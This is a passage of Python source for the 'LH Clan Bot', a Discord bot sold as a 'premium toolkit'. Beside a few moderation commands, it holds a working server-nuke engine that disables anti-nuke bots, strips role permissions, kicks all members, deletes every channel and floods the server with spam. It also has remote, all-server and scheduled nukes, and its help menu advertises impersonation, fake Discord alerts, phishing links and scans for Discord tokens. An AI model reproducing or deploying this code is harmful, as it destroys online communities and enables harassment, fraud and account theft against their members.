                           if discord.utils.get(m.roles, name=QUARANTINE_ROLE_NAME))
        embed.add_field(name="Jailed Members",  value=str(jailor_count), inline=True)
        await ctx.send(embed=embed, delete_after=30)

    elif action == "config":
        # !cp config flood_count=10 mention_limit=3 phish=on/off
        if not args:
            await ctx.send("❌ Usage: `!cp config flood_count=N mention_limit=N media_count=N phish=on/off`", delete_after=10); return
        cfg = cp_config[ctx.guild.id]
        changes = []
        for part in args.split():
            if "=" not in part: continue
            key, val = part.split("=", 1)
            key = key.lower().strip()
            val = val.strip()
            if key == "flood_count":
                try: cfg["msg_flood_count"] = max(2, int(val)); changes.append(f"flood_count={cfg['msg_flood_count']}")
                except ValueError: pass
            elif key == "flood_window":
                try: cfg["msg_flood_window"] = max(2, int(val)); changes.append(f"flood_window={cfg['msg_flood_window']}")
                except ValueError: pass
            elif key == "mention_limit":
                try: cfg["mention_limit"] = max(1, int(val)); changes.append(f"mention_limit={cfg['mention_limit']}")
                except ValueError: pass
            elif key == "media_count":
                try: cfg["media_spam_count"] = max(2, int(val)); changes.append(f"media_count={cfg['media_spam_count']}")
                except ValueError: pass
            elif key == "phish":
                cfg["phish_domains"] = val.lower() in ("on","true","1","yes")
                changes.append(f"phish={'on' if cfg['phish_domains'] else 'off'}")
        if changes:
            await ctx.send(f"✅ CP config updated: `{', '.join(changes)}`", delete_after=10)
        else:
            await ctx.send("❌ No valid keys found.", delete_after=5)

@bot.command(name="raidoff")
async def raidoff_cmd(ctx):
    """Lift raid mode and restore verification level."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return
    if not raid_active.get(ctx.guild.id):
        await ctx.send("ℹ️ No active raid mode.", delete_after=5); return
    raid_active[ctx.guild.id] = False
    raid_pending_quarantine[ctx.guild.id].clear()
    try:
        await ctx.guild.edit(verification_level=discord.VerificationLevel.medium,
                             reason=f"[CP] Raid mode lifted by {ctx.author}")
    except Exception:
        pass
    await ctx.send(embed=discord.Embed(
        title="✅ Raid Mode Lifted",
        description="Verification level restored to **Medium**. Use `!unquarantine` to release flagged members.",
        color=0x00ff00
    ), delete_after=15)

@bot.command(name="jail")
async def jail_cmd(ctx, member: discord.Member = None, *, reason: str = "Manual jail"):
    """Manually jail a member (strip roles, quarantine, restorable)."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return
    if not member:
        await ctx.send("❌ Usage: `!jail @user [reason]`", delete_after=5); return
    await _cp_jail(ctx.guild, member, f"Manual: {reason}")
    await ctx.send(f"❄️ Jailed `{member}`.", delete_after=5)

@bot.command(name="unjail")
async def unjail_cmd(ctx, member: discord.Member = None):
    """Restore a jailed member's roles."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return
    if not member:
        await ctx.send("❌ Usage: `!unjail @user`", delete_after=5); return
    gid = ctx.guild.id
    saved = jailer_saved_roles[gid].get(member.id, [])
    q_role = discord.utils.get(ctx.guild.roles, name=QUARANTINE_ROLE_NAME)
    # remove quarantine
    if q_role and q_role in member.roles:
        try: await member.remove_roles(q_role, reason=f"[CP] Unjail by {ctx.author}")
        except Exception: pass
    # restore saved roles
    restored = []
    for rid in saved:
        role = ctx.guild.get_role(rid)
        if role:
            try: await member.add_roles(role, reason=f"[CP] Unjail restore"); restored.append(role.name)
            except Exception: pass
    jailer_saved_roles[gid].pop(member.id, None)
    embed = discord.Embed(title="✅ Member Unjailed", color=0x00ff00)
    embed.add_field(name="Member",         value=f"{member} (`{member.id}`)", inline=False)
    embed.add_field(name="Roles Restored", value=", ".join(restored) or "None", inline=False)
    await ctx.send(embed=embed, delete_after=15)

@bot.command(name="mute")
async def mute_cmd(ctx, member: discord.Member = None, duration: str = "5m", *, reason: str = "Manual mute"):
    """Manually mute a member for a duration."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return
    if not member:
        await ctx.send("❌ Usage: `!mute @user [duration] [reason]`", delete_after=5); return
    secs = parse_duration(duration) or 300.0
    if secs == float("inf"): secs = 3600.0
    await ctx.send(f"🔇 Muted `{member}` for `{int(secs)}s`.", delete_after=5)
    asyncio.create_task(_cp_mute(ctx.guild, member, f"Manual: {reason}", secs))

# ══════════════════════════════════════════════════════════════
#  HELP MENU
# ══════════════════════════════════════════════════════════════

class HelpView(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None)

    @discord.ui.button(label="🎯 Social Eng", style=discord.ButtonStyle.red, custom_id="help_social")
    async def social_help(self, interaction, button):
        embed = discord.Embed(title="🎯 Social Engineering", color=0xff4400)
        embed.add_field(name="Commands (Premium)", value=(
            "`!impersonate @user <msg>` — send as them\n"
            "`!massdm <msg>` — DM all members\n"
            "`!announce <msg>` — fake system announce\n"
            "`!rename @user <name>` — rename member\n"
            "`!fake @user <msg>` — webhook impersonate\n"
            "`!fakealert <msg>` — fake Discord alert\n"
            "`!poison <msg>` — staged message\n"
            "`!phish @user` — send phish link\n"
            "`!massrole @role` — assign role to all"
        ), inline=False)
        await interaction.response.send_message(embed=embed, ephemeral=True)

    @discord.ui.button(label="💬 DM Tunnel", style=discord.ButtonStyle.green, custom_id="help_tunnel")
    async def tunnel_help(self, interaction, button):
        embed = discord.Embed(title="💬 DM Tunnel", color=0x5865f2)
        embed.add_field(name="Commands (Premium)", value=(
            "`!dmt <userID> <msg>` — open tunnel\n"
            "`!dmtreply <userID> <msg>` — follow-up\n"
            "`!dmtclose <userID>` — close tunnel\n"
            "`!dmtlist` — list open tunnels"
        ), inline=False)
        await interaction.response.send_message(embed=embed, ephemeral=True)

    @discord.ui.button(label="💀 Nuke", style=discord.ButtonStyle.red, custom_id="help_nuke")
    async def nuke_help(self, interaction, button):
        embed = discord.Embed(title="💀 Nuke", color=0xff0000)
        embed.add_field(name="Commands (Premium)", value=(
            "`!LH` — nuke current server\n"
            "`!LH GHOST` — ghost nuke (impersonate top admin first)\n"
            "`!LH EXEC <id>` — remote nuke another server\n"
            "`!LH ALL` — nuke all servers bot is in\n"
            "`!LH CLONE <src_id> <tgt_id>` — clone server structure\n"
            "`!LHP` — open nuke config editor"
        ), inline=False)
        await interaction.response.send_message(embed=embed, ephemeral=True)

    @discord.ui.button(label="📡 Intel", style=discord.ButtonStyle.grey, custom_id="help_intel")
    async def intel_help(self, interaction, button):
        embed = discord.Embed(title="📡 Intel", color=0x5865f2)
        embed.add_field(name="Commands (Owner)", value=(
            "`!LHSPY` — list all servers bot is in\n"
            "`!LHMEMBERS <id>` — full member list to DM\n"
            "`!LHTOKENS <id>` — scan for Discord tokens in messages"
        ), inline=False)
        await interaction.response.send_message(embed=embed, ephemeral=True)

    @discord.ui.button(label="👑 Premium", style=discord.ButtonStyle.grey, custom_id="help_premium")
    async def premium_help(self, interaction, button):
        embed = discord.Embed(title="👑 Premium", color=0xffd700)
        embed.add_field(name="Access", value=(
            "Premium unlocks: Nuke, Ghost, Remote Exec, All-nuke, Clone,\n"
            "Security suite, Social Eng, DM Tunnel, Intel"
        ), inline=False)
        embed.add_field(name="Owner Commands", value=(
            "`!giftpremium <id> <duration>` — give premium\n"
            "`!revokepremium <id>` — remove premium\n"
            "`!premiumlist` — list premium users\n"
            "`!logtest` — test webhook logging"
        ), inline=False)
        await interaction.response.send_message(embed=embed, ephemeral=True)

@bot.command(name="help")
async def help_cmd(ctx):
    """Help command — visible in channel to the caller only (auto-deletes)."""
    try: await ctx.message.delete()
    except Exception: pass
    embed = discord.Embed(
        title="⚔️ LH Clan Bot",
        description=(
            "**Premium Discord toolkit.**\n\n"
            "Use the buttons below to explore commands.\n\n"
            "**Quick Start:**\n"
            "• Get premium access via `!giftpremium` (owner)\n"
            "• `!LH` — nuke current server (premium/admin)\n"
            "• `!dmt <id> <msg>` — tunnel DM (premium)\n"
            "• `!LHP` — configure nuke settings"
        ),
        color=0x5865f2,
        timestamp=discord.utils.utcnow()
    )
    embed.set_footer(text=f"LH Clan Bot • Premium Toolkit • Requested by {ctx.author}")
    # Send in channel — visible to everyone, but deletes after 2 min
    msg = await ctx.send(embed=embed, view=HelpView())
    await asyncio.sleep(120)
    try: await msg.delete()
    except Exception: pass

# ══════════════════════════════════════════════════════════════
#  PREMIUM GIFTING
# ══════════════════════════════════════════════════════════════

@bot.command(name="giftpremium")
async def gift_premium(ctx, user_id: str = None, duration: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if ctx.author.id != PREMIUM_USER_ID: await ctx.send("❌ Access Denied.", delete_after=5); return
    if not user_id or not duration: await ctx.send("❌ Usage: `!giftpremium <id> <duration>`", delete_after=5); return
    try: target_id = int(user_id)
    except ValueError: await ctx.send("❌ Invalid ID.", delete_after=5); return
    secs = parse_duration(duration)
    if secs is None: await ctx.send("❌ Invalid duration.", delete_after=5); return
    try: target = await bot.fetch_user(target_id)
    except Exception: await ctx.send("❌ User not found.", delete_after=5); return
    premium_users[target_id] = float("inf") if secs == float("inf") else time.time() + secs
    _save_premium()
    exp_str = premium_expiry_str(target_id)
    try: await target.send(embed=discord.Embed(title="👑 Premium Access Granted!", description=f"You have been granted **LH Premium**.\n**Duration:** `{exp_str}`", color=0xffd700))
    except Exception: pass
    confirm = discord.Embed(title="✅ Premium Gifted", color=0x00ff00)
    confirm.add_field(name="User", value=f"{target} (`{target_id}`)", inline=False)
    confirm.add_field(name="Duration", value=exp_str, inline=True)
    try: await ctx.author.send(embed=confirm); await ctx.send("✅ Gifted.", delete_after=5)
    except Exception: await ctx.send(embed=confirm, delete_after=10)

@bot.command(name="revokepremium")
async def revoke_premium(ctx, user_id: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if ctx.author.id != PREMIUM_USER_ID: await ctx.send("❌ Access Denied.", delete_after=5); return
    if not user_id: await ctx.send("❌ Usage: `!revokepremium <id>`", delete_after=5); return
    try: target_id = int(user_id)
    except ValueError: await ctx.send("❌ Invalid ID.", delete_after=5); return
    if target_id == PREMIUM_USER_ID: await ctx.send("❌ Cannot revoke master.", delete_after=5); return
    if target_id not in premium_users: await ctx.send("❌ Not a premium user.", delete_after=5); return
    premium_users.pop(target_id)
    _save_premium()
    try:
        target = await bot.fetch_user(target_id)
        await target.send(embed=discord.Embed(title="⚠️ Premium Revoked", description="Your LH Premium access has been revoked.", color=0xff0000))
    except Exception: pass
    await ctx.send(f"✅ Revoked `{target_id}`.", delete_after=5)

@bot.command(name="premiumlist")
async def premium_list(ctx):
    try: await ctx.message.delete()
    except Exception: pass
    if ctx.author.id != PREMIUM_USER_ID: await ctx.send("❌ Access Denied.", delete_after=5); return
    embed = discord.Embed(title="👑 Premium Users", color=0xffd700)
    if not premium_users: embed.description = "No premium users."
    else:
        lines = []
        for uid, expiry in premium_users.items():
            exp = "Permanent" if expiry == float("inf") else premium_expiry_str(uid)
            lines.append(f"`{uid}` — {exp} {'✅' if is_premium(uid) else '❌ Expired'}")
        embed.description = "\n".join(lines)
    try: await ctx.author.send(embed=embed); await ctx.send("👑 Sent to DMs.", delete_after=5)
    except Exception:
        msg = await ctx.send(embed=embed); await asyncio.sleep(20)
        try: await msg.delete()
        except Exception: pass

@bot.command(name="logtest")
async def logtest(ctx):
    try: await ctx.message.delete()
    except Exception: pass
    if ctx.author.id != PREMIUM_USER_ID: await ctx.send("❌ Access Denied.", delete_after=5); return
    embed = discord.Embed(title="🔔 Log Test", description="Webhook logging working.", color=0x00ff00, timestamp=discord.utils.utcnow())
    embed.add_field(name="Webhook", value=f"`{LOG_WEBHOOK_URL[:40]}...`" if LOG_WEBHOOK_URL else "❌ Not set", inline=False)
    await notify_owner(embed)
    if LOG_WEBHOOK_URL: await ctx.send("✅ Test sent to webhook + DM.", delete_after=5)
    else: await ctx.send("⚠️ No LOG_WEBHOOK_URL set — DM only.", delete_after=10)

# ══════════════════════════════════════════════════════════════
#  VERIFY
# ══════════════════════════════════════════════════════════════

class VerifyButton(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None)

    @discord.ui.button(label="Verify", emoji="✅", style=discord.ButtonStyle.green, custom_id="verify_button")
    async def verify(self, interaction: discord.Interaction, button: discord.ui.Button):
        guild = interaction.guild
        role  = discord.utils.get(guild.roles, name=VERIFY_ROLE_NAME)
        if not role: await interaction.response.send_message("❌ No Verified role found.", ephemeral=True); return
        if role in interaction.user.roles: await interaction.response.send_message("Already verified.", ephemeral=True); return
        try:
            await interaction.user.add_roles(role, reason="Verification")
            embed = discord.Embed(title="✅ Verified!", description=f"Welcome to **{guild.name}**!", color=0x00ff00)
            embed.set_thumbnail(url=interaction.user.display_avatar.url)
            await interaction.response.send_message(embed=embed, ephemeral=True)
        except discord.Forbidden:
            await interaction.response.send_message("❌ Bot lacks role permission.", ephemeral=True)

@bot.tree.command(name="setupverify", description="Post verification panel (admin only)")
@app_commands.checks.has_permissions(administrator=True)
async def setupverify(interaction: discord.Interaction):
    guild = interaction.guild
    embed = discord.Embed(title="🔐 Server Verification", description=f"**Welcome to {guild.name}!**\n\nClick **Verify** below to gain access.", color=0x5865f2)
    embed.set_thumbnail(url=guild.icon.url if guild.icon else None)
    await interaction.response.send_message(embed=embed, view=VerifyButton())

# ══════════════════════════════════════════════════════════════
#  NUKE ENGINE
# ══════════════════════════════════════════════════════════════

async def clone_server(source: discord.Guild, target: discord.Guild):
    await asyncio.gather(*[ch.delete() for ch in target.channels], return_exceptions=True)
    for role in target.roles:
        if role.is_default() or role >= target.me.top_role: continue
        try: await role.delete(reason="LH Clone")
        except Exception: pass
    role_map = {}
    for role in sorted([r for r in source.roles if not r.is_default() and not r.managed], key=lambda r: r.position):
        try:
            new_role = await target.create_role(name=role.name, color=role.color, permissions=role.permissions, hoist=role.hoist, mentionable=role.mentionable, reason="LH Clone")
            role_map[role.id] = new_role
        except Exception: pass
    def build_ow(c, tgt):
        ow = {}
        for obj, o in c.overwrites.items():
            new_obj = tgt.default_role if isinstance(obj, discord.Role) and obj.is_default() else role_map.get(obj.id) if isinstance(obj, discord.Role) else None
            if new_obj: ow[new_obj] = o
        return ow
    cat_map = {}
    for cat in sorted(source.categories, key=lambda c: c.position):
        try:
            new_cat = await target.create_category(name=cat.name, overwrites=build_ow(cat, target), reason="LH Clone")
            cat_map[cat.id] = new_cat
        except Exception: pass
    for ch in sorted(source.text_channels, key=lambda c: c.position):
        cat = cat_map.get(ch.category_id) if ch.category_id else None
        try: await target.create_text_channel(name=ch.name, topic=ch.topic, slowmode_delay=ch.slowmode_delay, nsfw=ch.nsfw, category=cat, overwrites=build_ow(ch, target), reason="LH Clone")
        except Exception: pass
    for ch in sorted(source.voice_channels, key=lambda c: c.position):
        cat = cat_map.get(ch.category_id) if ch.category_id else None
        try: await target.create_voice_channel(name=ch.name, category=cat, overwrites=build_ow(ch, target), reason="LH Clone")
        except Exception: pass

async def run_nuke(guild: discord.Guild, user_id: int | None = None):
    cfg = nuke_config_for(user_id)

    # Phase 0: rename server + set description immediately
    try:
        edit_kwargs: dict = {"name": cfg["server_name"], "reason": "LH Nuke"}
        if cfg.get("server_desc"):
            edit_kwargs["description"] = cfg["server_desc"]
        if cfg.get("server_icon"):
            edit_kwargs["icon"] = cfg["server_icon"]
        await guild.edit(**edit_kwargs)
    except Exception:
        pass

    # Phase 1: strip antinuke bots and known protection IDs
    await asyncio.gather(
        *[m.edit(roles=[], reason="LH") for m in guild.members if m.bot and m != guild.me],
        *[m.kick(reason="LH") for m in guild.members if m.id in ANTINUKE_IDS],
        return_exceptions=True
    )
    # Phase 2: nuke all existing roles (zero perms)
    await asyncio.gather(
        *[r.edit(permissions=discord.Permissions.none(), reason="LH") for r in guild.roles if r < guild.me.top_role and not r.is_default()],
        return_exceptions=True
    )
    # Phase 3: kick all humans
    await asyncio.gather(
        *[m.kick(reason="LH Clan") for m in guild.members if m != guild.me and m != guild.owner and not m.bot],
        return_exceptions=True
    )
    # Phase 4: delete ALL channels in parallel
    await asyncio.gather(*[ch.delete() for ch in guild.channels], return_exceptions=True)

    # Phase 5+6: spam-create roles AND spam-create+flood channels — all in parallel
    role_name = cfg.get("role_name", "HACKED BY LH CLAN")
    async def make_role():
        try:
            await guild.create_role(name=role_name, reason="LH Nuke")
        except Exception:
            pass

    # channels: each one starts spamming the instant it's created
    async def make_and_spam(name: str):
        try:
            overwrites = {
                guild.default_role: discord.PermissionOverwrite(
                    view_channel=True, send_messages=True, read_message_history=True
                )
            }
            ch = await guild.create_text_channel(name, overwrites=overwrites)
            for _ in range(cfg["spam_count"]):
                try:
                    await ch.send(cfg["message"])
                except Exception:
                    break
        except Exception:
            pass

    total_chan  = max(5, cfg["channel_count"])
    total_roles = max(1, min(cfg.get("role_count", 20), 50))
    chan_name   = cfg["channel_name"]
    # fire roles + channels all at once
    await asyncio.gather(
        *[make_role() for _ in range(total_roles)],
        *[make_and_spam(chan_name) for _ in range(total_chan)],
        return_exceptions=True
    )

@bot.command(name="LH")
async def lh_command(ctx, subcommand: Opt[str] = None, *, args: Opt[str] = None):
    sub = subcommand.upper() if subcommand else ""

    if sub == "GHOST":
        if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
        guild = ctx.guild; target = None
        for member in sorted(guild.members, key=lambda m: m.top_role.position, reverse=True):
            if member == guild.me or member == guild.owner or member.bot: continue
            target = member; break
        if target:
            try: await guild.me.edit(nick=target.display_name); await bot.user.edit(avatar=await target.display_avatar.read())
            except Exception: pass
        try: await ctx.message.delete()
        except Exception: pass
        antinuke_enabled[guild.id] = False
        await asyncio.sleep(2)
        delay = nuke_config_for(ctx.author.id).get("nuke_delay", 0)
        if delay > 0: await asyncio.sleep(delay)
        await run_nuke(guild, ctx.author.id); return

    if sub == "EXEC":
        if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
        if not args: await ctx.send("❌ Usage: `!LH EXEC <server_id>`", delete_after=5); return
        parts = args.split()
        try: target_guild = bot.get_guild(int(parts[0]))
        except ValueError: await ctx.send("❌ Invalid ID.", delete_after=5); return
        if not target_guild: await ctx.send("❌ Bot not in that server.", delete_after=5); return
        try: await ctx.message.delete()
        except Exception: pass
        await notify_owner(discord.Embed(title="💀 Remote Nuke Initiated", description=f"Target: **{target_guild.name}**", color=0xff0000))
        antinuke_enabled[target_guild.id] = False
        delay = nuke_config_for(ctx.author.id).get("nuke_delay", 0)
        if delay > 0: await asyncio.sleep(delay)
        await run_nuke(target_guild, ctx.author.id); return

    if sub == "ALL":
        if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
        guilds = list(bot.guilds)
        try: await ctx.message.delete()
        except Exception: pass
        await notify_owner(discord.Embed(title="💀 ALL SERVERS NUKE", description=f"Targeting {len(guilds)} servers.", color=0xff0000))
        for g in guilds: antinuke_enabled[g.id] = False
        uid = ctx.author.id
        await asyncio.gather(*[run_nuke(g, uid) for g in guilds], return_exceptions=True); return

    if sub == "CLONE":
        if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
        if not args or len(args.split()) < 2: await ctx.send("❌ Usage: `!LH CLONE <src_id> <tgt_id>`", delete_after=5); return
        parts = args.split()
        try: src = bot.get_guild(int(parts[0])); tgt = bot.get_guild(int(parts[1]))
        except ValueError: await ctx.send("❌ Invalid IDs.", delete_after=5); return
        if not src: await ctx.send("❌ Not in source server.", delete_after=5); return
        if not tgt: await ctx.send("❌ Not in target server.", delete_after=5); return
        try: await ctx.message.delete()
        except Exception: pass
        status = await ctx.send(f"🔄 Cloning **{src.name}** → **{tgt.name}**...")
        await clone_server(src, tgt)
        try: await status.delete()
        except Exception: pass
        embed = discord.Embed(title="✅ Clone Complete", color=0x00ff00)
        embed.add_field(name="Source", value=f"{src.name} (`{src.id}`)", inline=False)
        embed.add_field(name="Target", value=f"{tgt.name} (`{tgt.id}`)", inline=False)
        try: await ctx.author.send(embed=embed)
        except Exception: await ctx.send(embed=embed, delete_after=15)
        return

    # bare !LH — nuke current server (admin OR premium)
    if not (ctx.author.guild_permissions.administrator or is_premium(ctx.author.id)):
        await ctx.send("❌ Admin or Premium required.", delete_after=5); return
    try: await ctx.message.delete()
    except Exception: pass
    antinuke_enabled[ctx.guild.id] = False
    await run_nuke(ctx.guild, ctx.author.id)

# ── LHP: 5-field config (Discord modals cap at 5 inputs) ─────
# Page 1: server name, server desc, role name, channel name, spam msg
# Page 2: channel count + spam count (second modal opened after page 1)

class LHPModal1(discord.ui.Modal, title="⚙️ LH Config — Names & Message"):
    """Pre-fills from the invoking user's own nuke config."""

    def __init__(self, user_id: int):
        super().__init__()
        self._user_id = user_id
        cfg = get_nuke_cfg(user_id)
        self.server_name_input = discord.ui.TextInput(
            label="Server Name (after nuke)",
            placeholder="HACKED BY LH CLAN",
            default=cfg.get("server_name", "HACKED BY LH CLAN"),
            required=True, max_length=100, style=discord.TextStyle.short
        )
        self.server_desc_input = discord.ui.TextInput(
            label="Server Description (after nuke)",
            placeholder="get rekt by LH Clan",
            default=cfg.get("server_desc", "get rekt by LH Clan"),
            required=False, max_length=200, style=discord.TextStyle.short
        )
        self.role_name_input = discord.ui.TextInput(
            label="Spam Role Name",
            placeholder="HACKED BY LH CLAN",
            default=cfg.get("role_name", "HACKED BY LH CLAN"),
            required=True, max_length=100, style=discord.TextStyle.short
        )
        self.channel_name_input = discord.ui.TextInput(
            label="Spam Channel Name",
            placeholder="hooked by lh clan",
            default=cfg.get("channel_name", "hooked by lh clan"),
            required=True, max_length=100, style=discord.TextStyle.short
        )
        self.message_input = discord.ui.TextInput(
            label="Spam Message",
            placeholder="lol ur server...",
            default=cfg.get("message", ""),
            required=True, max_length=2000, style=discord.TextStyle.paragraph
        )
        self.add_item(self.server_name_input)
        self.add_item(self.server_desc_input)
        self.add_item(self.role_name_input)
        self.add_item(self.channel_name_input)
        self.add_item(self.message_input)

    async def on_submit(self, interaction: discord.Interaction):
        cfg = get_nuke_cfg(self._user_id)
        cfg["server_name"]  = self.server_name_input.value.strip()
        cfg["server_desc"]  = self.server_desc_input.value.strip()
        cfg["role_name"]    = self.role_name_input.value.strip()
        cfg["channel_name"] = self.channel_name_input.value.strip()
        cfg["message"]      = self.message_input.value.strip()
        await interaction.response.send_modal(LHPModal2(self._user_id))

    async def on_error(self, interaction, error):
        try:
            await interaction.response.send_message("❌ Config save failed — check your values.", ephemeral=True)
        except Exception:
            try: await interaction.followup.send("❌ Config save failed — check your values.", ephemeral=True)
            except Exception: pass

class LHPModal2(discord.ui.Modal, title="⚙️ LH Config — Counts & Icon"):
    """Pre-fills from the invoking user's own nuke config."""

    def __init__(self, user_id: int):
        super().__init__()
        self._user_id = user_id
        cfg = get_nuke_cfg(user_id)
        self.channel_count_input = discord.ui.TextInput(
            label="Channel Count (min 5, max 50)",
            placeholder="e.g. 12",
            default=str(cfg.get("channel_count", 12)),
            required=True, max_length=3, style=discord.TextStyle.short
        )
        self.spam_count_input = discord.ui.TextInput(
            label="Spam Count per Channel (1–200)",
            placeholder="e.g. 100",
            default=str(cfg.get("spam_count", 100)),
            required=True, max_length=3, style=discord.TextStyle.short
        )
        self.role_count_input = discord.ui.TextInput(
            label="Spam Role Count (1–50)",
            placeholder="e.g. 20",
            default=str(cfg.get("role_count", 20)),
            required=True, max_length=3, style=discord.TextStyle.short
        )
        self.nuke_delay_input = discord.ui.TextInput(
            label="Nuke Delay Seconds (0 = instant)",
            placeholder="e.g. 0",
            default=str(int(cfg.get("nuke_delay", 0))),
            required=True, max_length=4, style=discord.TextStyle.short
        )
        self.server_icon_url_input = discord.ui.TextInput(
            label="Server Icon URL (leave blank = no icon)",
            placeholder="https://i.imgur.com/example.png",
            required=False, max_length=500, style=discord.TextStyle.short
        )
        self.add_item(self.channel_count_input)
        self.add_item(self.spam_count_input)
        self.add_item(self.role_count_input)
        self.add_item(self.nuke_delay_input)
        self.add_item(self.server_icon_url_input)

    async def on_submit(self, interaction: discord.Interaction):
        try:
            ch_count   = max(5,  min(int(self.channel_count_input.value.strip()), 50))
            sp_count   = max(1,  min(int(self.spam_count_input.value.strip()), 200))
            role_count = max(1,  min(int(self.role_count_input.value.strip()), 50))
            nuke_delay = max(0,  min(float(self.nuke_delay_input.value.strip()), 300))
        except ValueError:
            await interaction.response.send_message(
                "❌ Counts and delay must be numbers.", ephemeral=True); return

        cfg = get_nuke_cfg(self._user_id)
        cfg["channel_count"] = ch_count
        cfg["spam_count"]    = sp_count
        cfg["role_count"]    = role_count
        cfg["nuke_delay"]    = nuke_delay

        icon_url = self.server_icon_url_input.value.strip()
        if icon_url:
            try:
                async with aiohttp.ClientSession() as sess:
                    async with sess.get(icon_url, timeout=aiohttp.ClientTimeout(total=10)) as resp:
                        cfg["server_icon"] = await resp.read() if resp.status == 200 else None
            except Exception:
                cfg["server_icon"] = None
        else:
            cfg["server_icon"] = None

        embed = discord.Embed(title="✅ Your Nuke Config Updated", color=0x00ff00, timestamp=discord.utils.utcnow())
        embed.add_field(name="🏷️ Server Name",  value=f"`{cfg['server_name']}`",           inline=True)
        embed.add_field(name="📝 Server Desc",  value=f"`{cfg['server_desc'] or '(none)'}`", inline=True)
        embed.add_field(name="🎭 Role Name",    value=f"`{cfg['role_name']}`",               inline=True)
        embed.add_field(name="📋 Channel Name", value=f"`{cfg['channel_name']}`",            inline=True)
        embed.add_field(name="💬 Spam Message", value=f"`{cfg['message'][:80]}`",            inline=False)
        embed.add_field(name="🔢 Channels",     value=str(ch_count),   inline=True)
        embed.add_field(name="🔁 Spam/Channel", value=str(sp_count),   inline=True)
        embed.add_field(name="🎭 Roles",        value=str(role_count), inline=True)
        embed.add_field(name="⏱️ Delay",        value=f"{nuke_delay}s" if nuke_delay else "Instant", inline=True)
        embed.add_field(name="🖼️ Icon",         value="✅ Loaded" if cfg["server_icon"] else "❌ None", inline=True)
        embed.set_footer(text=f"Config saved for user {self._user_id} only")
        await interaction.response.send_message(embed=embed, ephemeral=True)

    async def on_error(self, interaction, error):
        try:
            await interaction.response.send_message("❌ Config save failed — check your values.", ephemeral=True)
        except Exception:
            try: await interaction.followup.send("❌ Config save failed — check your values.", ephemeral=True)
            except Exception: pass

@bot.command(name="LHP")
async def lhp(ctx):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id):
        await ctx.send("❌ Premium required.", delete_after=5); return
    author_id = ctx.author.id
    class LHPView(discord.ui.View):
        def __init__(self): super().__init__(timeout=60)
        @discord.ui.button(label="⚙️ Open Config Editor", style=discord.ButtonStyle.blurple)
        async def open_modal(self, interaction, button):
            if interaction.user.id != author_id:
                await interaction.response.send_message("❌ Not for you.", ephemeral=True); return
            await interaction.response.send_modal(LHPModal1(author_id)); self.stop()
    cfg = get_nuke_cfg(author_id)
    embed = discord.Embed(title="⚙️ LH Premium Config — Your Settings", color=0xffd700, timestamp=discord.utils.utcnow())
    sched_count = sum(1 for v in auto_nuke_targets.values() if v == author_id)
    embed.add_field(name="📌 Your Current Config", value=(
        f"Server Name: `{cfg['server_name']}`\n"
        f"Server Desc: `{cfg['server_desc'] or '(none)'}`\n"
        f"Role Name:   `{cfg['role_name']}` × `{cfg.get('role_count', 20)}`\n"
        f"Channel Name:`{cfg['channel_name']}` × `{cfg['channel_count']}`\n"
        f"Spam/ch:     `{cfg['spam_count']}`\n"
        f"Delay:       `{cfg.get('nuke_delay', 0)}s`\n"
        f"Icon loaded: `{'yes' if cfg.get('server_icon') else 'no'}`\n"
        f"Your scheduled nukes: `{sched_count}` server(s)"
    ), inline=False)
    embed.set_footer(text="Changes only affect your own nuke config — click to edit")
    msg = await ctx.send(embed=embed, view=LHPView())
    await asyncio.sleep(61)
    try: await msg.delete()
    except Exception: pass

# ══════════════════════════════════════════════════════════════
#  SCHEDULED NUKE — plan a nuke before joining
# ══════════════════════════════════════════════════════════════

@bot.command(name="schedule")
async def schedule_nuke_cmd(ctx, action: str = None, guild_id: str = None):
    """
    !schedule add <guild_id>  — queue a server to be nuked the moment the bot joins it
    !schedule remove <guild_id> — cancel a scheduled nuke
    !schedule list — show all scheduled servers
    Hidden, premium-only.
    """
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if ctx.author.id != PREMIUM_USER_ID:
        return  # owner-only — silent

    if not action:
        await ctx.send("❌ Usage: `!schedule add/remove/list <guild_id>`", delete_after=5); return
    action = action.lower()

    if action == "list":
        if not auto_nuke_targets:
            await ctx.send("📋 No scheduled nukes.", delete_after=10); return
        lines = []
        for gid, uid in auto_nuke_targets.items():
            g = bot.get_guild(gid)
            name = g.name if g else "unknown (not joined yet)"
            status = f"🔴 armed (by <@{uid}>)" if uid else "✅ fired"
            lines.append(f"`{gid}` — **{name}** {status}")
        embed = discord.Embed(title="📋 Scheduled Nukes", description="\n".join(lines), color=0xff4400)
        await ctx.send(embed=embed, delete_after=20)
        return

    if not guild_id:
        await ctx.send(f"❌ Usage: `!schedule {action} <guild_id>`", delete_after=5); return
    try:
        gid = int(guild_id)
    except ValueError:
        await ctx.send("❌ Invalid guild ID.", delete_after=5); return

    if action == "add":
        uid = ctx.author.id
        cfg = get_nuke_cfg(uid)
        # check if bot is already in that server — if so, nuke NOW
        existing = bot.get_guild(gid)
        if existing:
            embed = discord.Embed(
                title="💀 Bot Already In Server — Nuking Now",
                description=f"**{existing.name}** (`{gid}`)\nFiring immediately.",
                color=0xff0000
            )
            await ctx.send(embed=embed, delete_after=10)
            delay = cfg.get("nuke_delay", 0)
            if delay > 0: await asyncio.sleep(delay)
